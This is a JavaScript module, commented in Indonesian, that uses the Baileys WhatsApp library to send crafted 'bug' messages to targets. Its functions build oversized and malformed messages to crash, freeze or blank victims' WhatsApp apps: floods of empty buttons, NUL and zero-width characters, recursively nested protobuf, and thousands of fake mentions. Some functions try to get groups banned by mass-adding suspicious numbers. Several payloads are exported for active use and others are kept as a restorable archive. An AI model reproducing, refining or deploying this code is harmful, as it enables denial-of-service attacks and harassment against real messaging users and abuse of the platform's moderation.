const { proto, prepareWAMessageMedia, generateWAMessageFromContent, jidNormalizedUser } = require('@whiskeysockets/baileys');
const logger = require('../utils/logger');
const { sleep } = require('../utils/helper');
const { FALLBACK_JPEG, getMedia } = require('./media');
const { relayContent, relayStatusMention, withRaisedProtoLimits } = require('./transport');

/**
 * Fungsi pengirim pesan teks 'hai' ke target JID
 * @param {object} sock - Baileys WASocket instance
 * @param {string} targetJid - Target nomor / group JID
 */
async function sendHai(sock, targetJid) {
  if (!sock) {
    throw new Error("Socket WhatsApp tidak aktif");
  }

  const jid = targetJid.includes('@') ? targetJid : `${targetJid}@s.whatsapp.net`;
  await sock.sendMessage(jid, { text: "hai" });
  logger.info('PAYLOAD', `Message 'hai' delivered to target ${jid}`);
  return 1;
}

function fakeMentionedJids(count) {
  return Array.from({ length: count }, () =>
    "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
  );
}

function resolveUserJid(raw) {
  const value = String(raw || '').trim();
  if (value.includes('@')) return value;
  return value.replace(/\D/g, '') + '@s.whatsapp.net';
}

function normalizeJidForCompare(raw) {
  if (!raw) return '';
  const value = String(raw).trim();
  if (!value) return '';
  try {
    return jidNormalizedUser(value);
  } catch (_) {
    return value.replace(/:\d+@/, '@');
  }
}

// Cache verifikasi admin per socket; loop 100x tidak perlu memanggil
// groupMetadata 100 kali untuk grup yang sama.
const GROUP_ADMIN_CACHE_TTL_MS = 60 * 1000;
const groupAdminCache = new WeakMap();

const GROUP_ADD_LIMIT = (() => {
  const parsed = parseInt(process.env.PAYLOAD_GROUP_ADD_LIMIT, 10);
  return Number.isFinite(parsed) && parsed > 0 ? parsed : 20;
})();

async function assertGroupAdmin(sock, group) {
  if (!sock || typeof sock.groupMetadata !== 'function') {
    throw new Error('groupMetadata tidak tersedia untuk verifikasi admin');
  }

  let perSocket = groupAdminCache.get(sock);
  if (!perSocket) {
    perSocket = new Map();
    groupAdminCache.set(sock, perSocket);
  }

  const cached = perSocket.get(group);
  if (cached && cached.expiresAt > Date.now()) {
    if (!cached.isAdmin) {
      throw new Error('Sender bukan admin grup; payload grup dibatalkan.');
    }
    return cached.metadata;
  }

  let metadata;
  try {
    metadata = await sock.groupMetadata(group);
  } catch (err) {
    throw new Error(`Gagal verifikasi admin grup: ${err.message}`);
  }

  const selfIds = new Set(
    [
      sock.user?.id,
      sock.user?.lid,
      sock.authState?.creds?.me?.id,
      sock.authState?.creds?.me?.lid,
    ]
      .map(normalizeJidForCompare)
      .filter(Boolean)
  );

  const participants = Array.isArray(metadata?.participants)
    ? metadata.participants
    : [];
  const me = participants.find((participant) =>
    [participant.id, participant.phoneNumber, participant.lid]
      .map(normalizeJidForCompare)
      .some((id) => id && selfIds.has(id))
  );
  const isAdmin = Boolean(
    me && (me.admin === 'admin' || me.admin === 'superadmin')
  );

  perSocket.set(group, {
    isAdmin,
    metadata,
    expiresAt: Date.now() + GROUP_ADMIN_CACHE_TTL_MS,
  });

  if (!isAdmin) {
    throw new Error('Sender bukan admin grup; payload grup dibatalkan.');
  }

  return metadata;
}

// ---------------------------------------------------------------------------
// FREEZE HOME (rorrr)
// Payload statis; template dibuat sekali lalu dipakai ulang.
// ---------------------------------------------------------------------------
let rorrrTemplate = null;

function buildRorrrTemplate() {
  if (rorrrTemplate) return rorrrTemplate;

  rorrrTemplate = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: {
            text: "damnnn",
            display_text: "\u200C",
          },
          nativeFlowInfo: {
            name: "single_select",
            paramsJson: JSON.stringify({
              icon: "document",
              title: "Thats?!",
              sections: Array.from({ length: 505555 }, () => ({})),
            }),
          },
          nativeFlowMessage: {
            buttons: Array.from({ length: 500000 }, () => ({})),
          },
        },
      },
    },
  };

  return rorrrTemplate;
}

async function rorrr(sock, target) {
  await relayContent(sock, target, buildRorrrTemplate());
  return 1;
}

// ---------------------------------------------------------------------------
// DELAY HARD (imagedelay)
// Media diambil dari aset lokal dan diunggah ulang; tidak ada URL expired.
// ---------------------------------------------------------------------------
async function imagedelay(sock, target) {
  const [imageUpload, documentUpload] = await Promise.all([
    getMedia(sock, 'image'),
    getMedia(sock, 'document'),
  ]);

  const imageMessage = {
    ...imageUpload.imageMessage,
    width: 9999,
    height: 9999,
    caption: "slashh-nocther.com" + "\u0000".repeat(450000),
    scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
    scanLengths: [
      9999999999999999999,
      9999999999999999999,
      9999999999999999999,
      9999999999999999999,
    ],
    midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0=",
    contextInfo: {
      mentionedJid: fakeMentionedJids(2000),
      forwardingScore: 999999999,
      isForwarded: true,
    },
  };

  await relayContent(sock, target, { imageMessage });

  const interactiveMessage = {
    header: {
      title: "Espire Reds Nocther" + "ꦾ࣯".repeat(30000),
      hasMediaAttachment: true,
      documentMessage: {
        ...documentUpload.documentMessage,
        pageCount: 1000,
      },
    },
    body: {
      text: "noctmodz.videy.co" + "\u0000".repeat(450000),
    },
    contextInfo: {
      mentionedJid: fakeMentionedJids(2000),
      forwardingScore: 999999999,
      isForwarded: true,
    },
  };

  await relayContent(sock, target, { interactiveMessage });
  return 2;
}

// ---------------------------------------------------------------------------
// CRASH NO CLICK (ForceVideo)
// Nested payload butuh limit rekursi protobuf di atas 100. Tanpa itu
// proto.Message.decode selalu gagal dan tidak ada satu pun relay terkirim.
// ---------------------------------------------------------------------------
const FORCE_VIDEO_TAGS = [
  [0xBA, 0x03],
  [0xD2, 0x04],
  [0xAA, 0x02],
];

const FORCE_VIDEO_DEPTHS = [];
for (let depth = 5000; depth >= 100; depth -= 400) {
  FORCE_VIDEO_DEPTHS.push(depth);
}

const forceVideoCache = new WeakMap(); // sock -> { mediaTag, payloads }

function encodeVarint(n) {
  const buf = [];
  while (n >= 0x80) {
    buf.push((n & 0x7f) | 0x80);
    n >>>= 7;
  }
  buf.push(n);
  return Buffer.from(buf);
}

function wrapLd(tag, data) {
  return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
}

async function buildForceVideoPayloads(videoMessage) {
  const basePayload = proto.Message.encode(
    proto.Message.fromObject({ videoMessage })
  ).finish();

  const inflate = (tag, depth) => {
    let buf = basePayload;
    for (let i = 0; i < depth; i++) {
      buf = wrapLd(tag, wrapLd([0x0A], buf));
    }
    return buf;
  };

  const payloads = [];

  for (const tag of FORCE_VIDEO_TAGS) {
    let decodedPayload = null;

    for (const depth of FORCE_VIDEO_DEPTHS) {
      try {
        const candidate = proto.Message.decode(inflate(tag, depth));
        proto.Message.encode(candidate).finish();
        decodedPayload = candidate;
        break;
      } catch (_) {
        // Coba depth berikutnya; stack limit tiap runtime bisa berbeda.
      }
    }

    if (decodedPayload) {
      payloads.push(decodedPayload);
    }
  }

  return payloads;
}

async function ForceVideo(sock, target) {
  const jids = (Array.isArray(target) ? target : [target])
    .map(resolveUserJid)
    .filter((jid) => jid.length > 15);

  if (!jids.length) return 0;

  const MAX_BATCH = 5;
  const DELAY_MS = 5000;

  const videoUpload = await getMedia(sock, 'video');
  const videoMessage = videoUpload.videoMessage;
  const mediaTag = `${videoMessage.url || ''}|${videoMessage.fileLength || ''}|${videoMessage.mediaKeyTimestamp || ''}`;

  let cached = forceVideoCache.get(sock);
  if (!cached || cached.mediaTag !== mediaTag) {
    const payloads = await withRaisedProtoLimits(() =>
      buildForceVideoPayloads(videoMessage)
    );
    cached = { mediaTag, payloads };
    forceVideoCache.set(sock, cached);
  }

  if (!cached.payloads.length) {
    throw new Error('ForceVideo: tidak ada payload yang lolos encode protobuf');
  }

  let totalSent = 0;

  for (let offset = 0; offset < jids.length; offset += MAX_BATCH) {
    const chunk = jids.slice(offset, offset + MAX_BATCH);
    const idx = Math.floor(offset / MAX_BATCH) + 1;

    if (idx > 1) {
      await sleep(DELAY_MS);
    }

    const suffix = idx > 1 ? `-${idx}` : '';
    const msgId = 'RayzethVideo' + Date.now().toString(36).toUpperCase() + suffix;

    for (const payload of cached.payloads) {
      // Limit rekursi hanya dinaikkan saat encode/relay payload ini,
      // tidak selama jeda antar batch.
      await withRaisedProtoLimits(() =>
        relayStatusMention(sock, target, payload, {
          messageId: msgId,
          statusJidList: chunk,
          mentionedJids: chunk,
        })
      );
      totalSent++;
    }
  }

  return totalSent;
}

// ---------------------------------------------------------------------------
// CRASH INVISIBLE (CosmicTr4sh)
// Field repeated (buttons) harus array; dulu string sehingga perilakunya
// bergantung pada coercion internal protobuf.
// ---------------------------------------------------------------------------
let cosmicParts = null;

function getCosmicParts() {
  if (cosmicParts) return cosmicParts;

  const repetition = 500000;
  const buttons = Array.from({ length: repetition }, () => ({}));
  const char = "\u5000".repeat(25000) + "\u0000".repeat(25000);

  cosmicParts = {
    buttons,
    char,
    secondMessage: {
      groupStatusMessageV2: {
        message: {
          messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2,
          },
          interactiveMessage: {
            body: {
              text: char,
            },
            nativeFlowMessage: {
              buttons,
            },
          },
        },
      },
    },
  };

  return cosmicParts;
}

async function CosmicTr4sh(sock, target) {
  const { buttons, secondMessage } = getCosmicParts();

  await relayContent(sock, target, {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          header: {
            locationMessage: {
              degreesLatitude: 0,
              degreesLongitude: 0,
            },
            hasMediaAttachment: true,
          },
          body: { text: "!" },
          nativeFlowMessage: {
            buttons,
          },
          contextInfo: {
            participant: target,
            mentionedJid: ["13135550002@s.whatsapp.net", target],
            isForwarded: true,
          },
        },
      },
    },
  });

  await sleep(1800);
  await relayContent(sock, target, secondMessage);
  return 2;
}

// ---------------------------------------------------------------------------
// BANNED GROUP (banngb1) & BANNED GROUP V2 (groupBanss)
// Operasi grup hanya dijalankan kalau sender benar-benar admin. Tanpa cek
// admin, payload lama bisa mengirim ribuan request yang pasti ditolak dan
// justru membahayakan akun sender.
// ---------------------------------------------------------------------------
async function banngb1(sock, target) {
  if (!sock || typeof sock.groupParticipantsUpdate !== 'function') {
    throw new Error('groupParticipantsUpdate tidak tersedia');
  }

  const jids = (Array.isArray(target) ? target : [target])
    .map(resolveUserJid)
    .filter((jid) => jid.endsWith('@g.us') && jid.length > 15);

  if (!jids.length) throw new Error('Target grup (@g.us) tidak valid');

  let updateOk = 0;
  let updateError = null;
  let textSent = 0;

  const tryUpdate = async (group, participants) => {
    try {
      await sock.groupParticipantsUpdate(group, participants, "add");
      updateOk++;
    } catch (err) {
      updateError = err;
    }
  };

  for (const group of jids) {
    await assertGroupAdmin(sock, group);

    await tryUpdate(group, ["13135550002@s.whatsapp.net"]);
    await tryUpdate(group, ['971500000000@s.whatsapp.net']);

    try {
      if (typeof sock.sendPresenceUpdate === 'function') {
        await sock.sendPresenceUpdate('composing', group);
      }
    } catch (_) {}

    const fakeNumbers = Array.from({ length: GROUP_ADD_LIMIT }, () =>
      Math.floor(Math.random() * 9000000000000) + 1000000000000 + '@s.whatsapp.net'
    );

    for (const fakeJid of fakeNumbers) {
      await tryUpdate(group, [fakeJid]);
      await sleep(30);
    }

    try {
      if (typeof sock.sendMessage === 'function') {
        await sock.sendMessage(group, { text: `lawik malah ke ban` });
        textSent++;
      }
    } catch (_) {}
  }

  if (updateOk === 0 && updateError) {
    throw updateError;
  }

  return updateOk + textSent;
}

const GROUP_BAN_FAKE_JIDS = [
  "447400000000@s.whatsapp.net",
  "61400000000@s.whatsapp.net",
  "6281234567890@s.whatsapp.net",
  "6287873499996@s.whatsapp.net",
  "6285655555555@s.whatsapp.net",
  "6289876543210@s.whatsapp.net",
  "6281111111111@s.whatsapp.net",
  "6282222222222@s.whatsapp.net",
  "6283333333333@s.whatsapp.net",
  "6284444444444@s.whatsapp.net",
  "6285555555555@s.whatsapp.net",
  "6286666666666@s.whatsapp.net",
  "6280000000000@s.whatsapp.net",
  "14155552671@s.whatsapp.net",
  "447400000000@s.whatsapp.net",
  "61400000000@s.whatsapp.net",
  "6281234567890@s.whatsapp.net",
  "6287873499996@s.whatsapp.net",
  "6285655555555@s.whatsapp.net",
  "6289876543210@s.whatsapp.net",
  "6281111111111@s.whatsapp.net",
  "6282222222222@s.whatsapp.net",
  "6283333333333@s.whatsapp.net",
  "6284444444444@s.whatsapp.net",
  "6285555555555@s.whatsapp.net",
  "6286666666666@s.whatsapp.net",
  "6287777777777@s.whatsapp.net",
  "6288888888888@s.whatsapp.net",
  "6289999999999@s.whatsapp.net",
  "6281000000001@s.whatsapp.net",
  "6281000000002@s.whatsapp.net",
  "6281000000003@s.whatsapp.net",
  "6280000000000@s.whatsapp.net",
  "14155552671@s.whatsapp.net",
  "447400000000@s.whatsapp.net",
  "61400000000@s.whatsapp.net",
  "6281234567890@s.whatsapp.net",
  "6287873499996@s.whatsapp.net",
  "6285655555555@s.whatsapp.net",
  "6289876543210@s.whatsapp.net",
  "6281111111111@s.whatsapp.net",
  "6282222222222@s.whatsapp.net",
  "6283333333333@s.whatsapp.net",
  "6284444444444@s.whatsapp.net",
  "6285555555555@s.whatsapp.net",
  "6286666666666@s.whatsapp.net",
  "6287777777777@s.whatsapp.net",
  "6288888888888@s.whatsapp.net",
  "6289999999999@s.whatsapp.net",
  "6281000000001@s.whatsapp.net",
  "6281000000002@s.whatsapp.net",
  "6281000000003@s.whatsapp.net",
  "6281000000004@s.whatsapp.net",
  "6281000000005@s.whatsapp.net",
  "6282000000001@s.whatsapp.net",
  "6282000000002@s.whatsapp.net",
  "6282000000003@s.whatsapp.net",
  "6282000000004@s.whatsapp.net",
  "6282000000005@s.whatsapp.net",
  "6283000000001@s.whatsapp.net",
  "6283000000002@s.whatsapp.net",
  "6283000000003@s.whatsapp.net",
  "6283000000004@s.whatsapp.net",
  "6283000000005@s.whatsapp.net",
];

async function groupBanss(sock, target) {
  if (!sock || typeof sock.groupParticipantsUpdate !== 'function') {
    throw new Error('groupParticipantsUpdate tidak tersedia');
  }
  if (!target || !target.endsWith('@g.us')) {
    throw new Error('Target grup (@g.us) tidak valid');
  }

  await assertGroupAdmin(sock, target);

  const fake = GROUP_BAN_FAKE_JIDS[Math.floor(Math.random() * GROUP_BAN_FAKE_JIDS.length)];

  try {
    await sock.groupParticipantsUpdate(target, [fake], "add");
    await sleep(2500);
    return 1;
  } catch (err) {
    await sleep(1500);
    throw err;
  }
}

// ---------------------------------------------------------------------------
// BLANK ANDROID (hu2n7sh)
// 10 percobaan per panggilan. Error per percobaan dicatat; kalau semuanya
// gagal, error dilempar supaya tidak dilaporkan sukses palsu.
// ---------------------------------------------------------------------------
let hu2n7shTemplate = null;

function buildHu2n7shTemplate() {
  if (hu2n7shTemplate) return hu2n7shTemplate;

  hu2n7shTemplate = {
    interactiveMessage: {
      header: {
        title: "\u000F".repeat(50000),
        subtitle: "\u000F".repeat(50000),
        bloksWidget: {
          uuid: "\u000F".repeat(50000),
          data: "[".repeat(50001),
          type: "\u000F".repeat(50000),
          fallback: "\u000F".repeat(50000),
        },
      },
      body: { text: "\u000F" },
      nativeFlowMessage: {
        // Dulu string "[".repeat(50000); array of empty button menghasilkan
        // byte protobuf yang sama tetapi sesuai schema repeated message.
        buttons: Array.from({ length: 50000 }, () => ({})),
      },
    },
  };

  return hu2n7shTemplate;
}

async function hu2n7sh(sock, target) {
  const template = buildHu2n7shTemplate();
  let sent = 0;
  let lastError = null;

  for (let i = 0; i < 10; i++) {
    try {
      await relayContent(sock, target, template);
      sent++;
    } catch (err) {
      lastError = err;
      logger.warn('PAYLOAD', `hu2n7sh percobaan ${i + 1}/10 gagal: ${err.message}`);
    }
  }

  if (sent === 0) {
    throw lastError || new Error('hu2n7sh: semua percobaan gagal');
  }

  return sent;
}

// ---------------------------------------------------------------------------
// [ORIGINAL, TIDAK DIUBAH] crlNezFlow — disimpan utuh untuk bisa dikembalikan
// menjadi payload crsh kapan saja.
// ---------------------------------------------------------------------------
async function crlNezFlow(sock, target) {
    const zabzibzub = (index = 1000) => {
        let q = {
            interactiveMessage: {
                header: {
                    imageMessage,
                    title: "R4LD7\n",
                    hasMediaAttachment: true
                },
                body: {
                    text: "R4LD7\n"
                },
                nativeFlowMessage: "@".repeat(500000)
            }
        };
        for (let i = 0; i < index; i++) {
            q = {
                extendedTextMessage: {
                    text: "\0",
                    contextInfo: {
                        quotedMessage: q
                    }
                }
            };
        }
        return q;
    };
    const {
        imageMessage
    } = await prepareWAMessageMedia({
        image: FALLBACK_JPEG
    }, {
        upload: sock.waUploadToServer
    });

    let totalSent = 0;
    for (let i = 0; i < 100; i++) {
        await sock.relayMessage(target, {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        body: {
                            text: "R4LD7\n"
                        },
                        carouselMessage: {
                            cards: [{
                                header: {
                                    imageMessage,
                                    title: "R4LD7\n",
                                    hasMediaAttachment: true,
                                    contextInfo: {
                                        pairedMediaType: "NON_PAIRED_MEDIA",
                                        isQuestion: true,
                                        isGroupStatus: true,
                                        quotedMessage: zabzibzub()
                                    }
                                },
                                nativeFlowMessage: {
                                    buttons: "@".repeat(500000)
                                }
                            }]
                        }
                    }
                }
            }
        }, {
          participant: true,
          noSelfSync: true,
        });
        totalSent++;
    }
    return totalSent;
}

// ---------------------------------------------------------------------------
// Payload FORCE CLOSE (efci) — dulu dipakai sementara sebagai crsh, sekarang
// menjadi payload tersendiri. crlNezFlow di atas tetap dipakai untuk crsh.
// ---------------------------------------------------------------------------
async function efci(sock, target) {
  const msg = {
    interactiveMessage: {
      body: {
        text: "\u0000T3P\u0000" + "𑇂𑆵𑆴𑆿".repeat(2000),
      },
      nativeFlowMessage: {
        buttons: [
          {
            name: "call_permission_request",
            buttonParamsJson: JSON.stringify({
              icon: "DEFAULT",
              action_selected: {},
            }),
          },
        ],
      },
      contextInfo: {
        mentionedJid: [target],
        forwardingScore: 9999,
        isForwarded: true,
      },
    },
  };

  let totalSent = 0;
  for (let i = 0; i < 50; i++) {
    const m = generateWAMessageFromContent(target, msg, {
      userJid: sock.user?.id,
    });
    await sock.relayMessage(target, m.message, {
      noSelfSync: true,
      messageId: m.key.id,
    });
    totalSent++;
  }
  return totalSent;
}

// ---------------------------------------------------------------------------
// BLANK ANDROID V2 (SelatanArea)
// Versi lama menghasilkan 43 MB per panggilan (4,3 GB untuk 100x) sehingga
// hampir pasti ditolak server / memutus socket. Ukuran diperkecil lewat
// PAYLOAD_ANDRO_SCALE (default 0.05) supaya tiap pesan tetap di bawah batas
// aman, structure payload tidak diubah.
// ---------------------------------------------------------------------------
function readPositiveNumberEnv(name, fallback) {
  const parsed = Number(process.env[name]);
  return Number.isFinite(parsed) && parsed > 0 ? parsed : fallback;
}

const ANDRO_SCALE = readPositiveNumberEnv('PAYLOAD_ANDRO_SCALE', 0.05);

const ANDRO_COUNTS = {
  nul: Math.max(1000, Math.round(999999 * ANDRO_SCALE)),
  zwsp: Math.max(1000, Math.round(999999 * ANDRO_SCALE)),
  cjk: Math.max(500, Math.round(99999 * ANDRO_SCALE)),
};

let selatanCache = null;

function buildSelatanMessages() {
  if (selatanCache) return selatanCache;

  const message1 = "\u0000".repeat(ANDRO_COUNTS.nul);
  const message2 = "\u200B".repeat(ANDRO_COUNTS.zwsp);
  const message3 = "\u300B".repeat(ANDRO_COUNTS.cjk);

  const msg = {
    interactiveMessage: {
      body: { text: "Area Selatan" + message2 },
      footer: { text: "Meta_AI" + message1 },
      nativeFlowMessage: {
        buttons: [
          {
            name: "cta_call",
            buttonParamsJson: JSON.stringify({
              display_text: message1,
              phone_number: "0".repeat(99999) + "+" + "0".repeat(99999),
            }),
          },
          {
            name: "cta_url",
            buttonParamsJson: JSON.stringify({
              display_text: message1 + message2,
              url: "https://t.me/caell_Reals07" + message1,
            }),
          },
          {
            name: "quick_reply",
            buttonParamsJson: JSON.stringify({
              display_text: message3,
              id: message3 + message1,
            }),
          },
        ],
      },
    },
  };

  const msg1 = {
    groupStatusMessageV2: {
      message: {
        interactiveResponseMessage: {
          body: {
            text: "Selatan Area" + message2,
            format: "DEFAULT",
          },
          nativeFlowResponseMessage: {
            name: "cta_url",
            paramsJson: `{"flow_cta":"${message1 + message2}"}`,
          },
          disappearingMode: {
            initiator: "CHANGED_IN_CHAT",
            trigger: message2 + "\n" + message3,
          },
        },
      },
    },
  };

  const msg2 = {
    groupStatusMessageV2: {
      message: {
        interactiveResponseMessage: {
          body: {
            text: "Selatan" + message3,
            format: "DEFAULT",
          },
          nativeFlowResponseMessage: {
            name: "cta_url",
            paramsJson: `{"flow_cta":"${message1 + message2 + message3}"}`,
            url: "https://mmg.whatsapp.net" + message1,
            merchantUrl: "t.me/caell_Reals07" + message2,
            version: 999999999,
          },
          disappearingMode: {
            initiator: "CHANGED_IN_CHAT",
            trigger: "CHAT_SETTING" + message1,
          },
          contextInfo: {
            stickerMessage: {
              paymentInviteMessage: {
                serviceType: 999999999,
                expiryTimestamp: Date.now() + 999999999999999,
              },
            },
          },
        },
      },
    },
  };

  selatanCache = { msg, msg1, msg2 };
  return selatanCache;
}

async function SelatanArea(sock, target) {
  const { msg, msg1, msg2 } = buildSelatanMessages();

  await relayContent(sock, target, msg);
  await relayContent(sock, target, msg1);
  await relayContent(sock, target, msg2);
  return 3;
}

// ---------------------------------------------------------------------------
// DELLAY (awh)
// ---------------------------------------------------------------------------
async function awh(sock, target) {
  const payload = {
    groupStatusMessageV2: {
      message: {
        extendedTextMessage: {
          text: "\u202e".repeat(100000),
          matchedText: "\u0000".repeat(100000),
          description: "\u0000".repeat(100000),
          title: "\u0000".repeat(1000),
          textArgb: 4294967295,
          backgroundArgb: 4294967295,
          font: 10,
          previewType: 5,
          jpegThumbnail: "",
          doNotPlayInline: true,
          contextInfo: {
            stanzaId: "376@s.whatsapp.net",
            participant: "0@s.whatsapp.net",
            mentionedJid: Array.from({ length: 2000 }, () =>
              Math.floor(Math.random() * 999999999) + "@s.whatsapp.net"
            ),
          },
        },
      },
    },
  };

  await sock.relayMessage(target, payload, {});
  return 1;
}

// ---------------------------------------------------------------------------
// FORCE CLOSE V1 (Knzcaraousel) — untuk target pribadi (bukan grup).
// ---------------------------------------------------------------------------
async function Knzcaraousel(sock, target) {
  const sleep = (ms) => new Promise((res) => setTimeout(res, ms));
  const rid = () => {
    if (typeof crypto !== "undefined" && crypto.randomUUID) return crypto.randomUUID();
    return Date.now().toString(36) + "-" + Math.random().toString(36).slice(2);
  };

  const invisible = "\u0000T3P\u0000".repeat(6700) + ("\u200B\u200C\u200D\u2060\uFEFF𑇂𑆵𑆴𑆿").repeat(50000);

  const cards = Array.from({ length: 5 }, (_, i) => ({
    cardIndex: i,
    text: invisible,
    extendedTextMessage: {
      text: invisible,
      matchedText: invisible,
      canonicalUrl: invisible,
      title: invisible,
      description: invisible,
      contextInfo: {
        mentionedJid: [target],
        forwardingScore: 9999,
        isForwarded: true
      }
    }
  }));

  const msg = {
    interactiveMessage: {
      header: {
        title: invisible,
        hasMediaAttachment: false
      },
      body: {
        text: invisible
      },
      carouselMessage: {
        cards: cards,
        messageVersion: 1
      },
      groupStatusV2: {
        text: invisible,
        cards: cards
      },
      contextInfo: {
        mentionedJid: [target],
        forwardingScore: 9999,
        isForwarded: true
      }
    },
    messageContextInfo: {
      deviceListMetadata: {},
      deviceListMetadataVersion: 2
    }
  };

  let sent = 0;
  for (let i = 0; i < 45; i++) {
    try {
      const messageId = rid() + "_" + Date.now() + "_" + i;
      const m = generateWAMessageFromContent(target, msg, {
        userJid: sock.user?.id,
        messageId: messageId
      });
      await sock.relayMessage(target, m.message, {
        noSelfSync: true,
        messageId: messageId
      });
      sent++;
    } catch (e) {
      console.error("[carouselStatus] iter " + i + " gagal:", e && e.message ? e.message : e);
    }
    await sleep(300);
  }
  return sent;
}

// ---------------------------------------------------------------------------
// BAN GRUB (bangroup) — untuk target grup.
// ---------------------------------------------------------------------------
async function bangroup(sock, groupJid) {
  const numbers = [
    '13135550002@s.whatsapp.net',
    '13135550003@s.whatsapp.net',
    '13135550004@s.whatsapp.net',
    '13135550005@s.whatsapp.net',
    '13135550006@s.whatsapp.net',
    '13135550007@s.whatsapp.net',
    '13135550008@s.whatsapp.net',
    '13135550009@s.whatsapp.net',
    '13135550010@s.whatsapp.net',
    '13135550011@s.whatsapp.net',
    '16505361212@s.whatsapp.net',
    '16506818649@s.whatsapp.net',
    '16505434800@s.whatsapp.net',
    '13165550001@s.whatsapp.net',
    '13165550002@s.whatsapp.net',
    '15517868423@s.whatsapp.net',
    '13135550012@s.whatsapp.net',
    '13135550013@s.whatsapp.net',
    '13135550014@s.whatsapp.net',
    '13135550015@s.whatsapp.net'
  ];

  let added = 0;
  for (let i = 0; i < numbers.length; i++) {
    try {
      await sock.groupParticipantsUpdate(groupJid, [numbers[i]], 'add');
      added++;
      console.log(`✅ [${i + 1}/${numbers.length}] Masuk: ${numbers[i]}`);
    } catch (e) {
      console.log(`❌ [${i + 1}/${numbers.length}] Gagal: ${numbers[i]} - ${e.message}`);
    }
    await new Promise(r => setTimeout(r, 2000));
  }

  console.log(`🔥 SELESAI! ${groupJid} kena tinjau!`);
  return added;
}

// ---------------------------------------------------------------------------
// EKSPOR AKTIF — FORCE CLOSE V2 (efci), FORCE CLOSE V1 (Knzcaraousel),
// DELLAY (awh), dan BAN GRUB (bangroup).
// Semua fungsi payload lain tetap utuh di file ini sebagai arsip, tetapi
// tidak diekspor dan tidak bisa dipanggil dari API sampai baris ekspornya
// dibuka kembali.
// ---------------------------------------------------------------------------
module.exports = {
  efci,
  Knzcaraousel,
  awh,
  bangroup,

  // =====================================================================
  // ARSIP FUNGSI PAYLOAD — buka komentar untuk memulihkan.
  // =====================================================================
  // sendHai,
  // rorrr,
  // imagedelay,
  // ForceVideo,
  // CosmicTr4sh,
  // banngb1,
  // SelatanArea,
  // groupBanss,
  // hu2n7sh,
  // crlNezFlow,

  // Disediakan untuk kebutuhan audit / tuning tanpa mengubah perilaku menu.
  _internal: {
    ANDRO_SCALE,
    ANDRO_COUNTS,
    FORCE_VIDEO_DEPTHS,
    GROUP_ADD_LIMIT,
  },
};
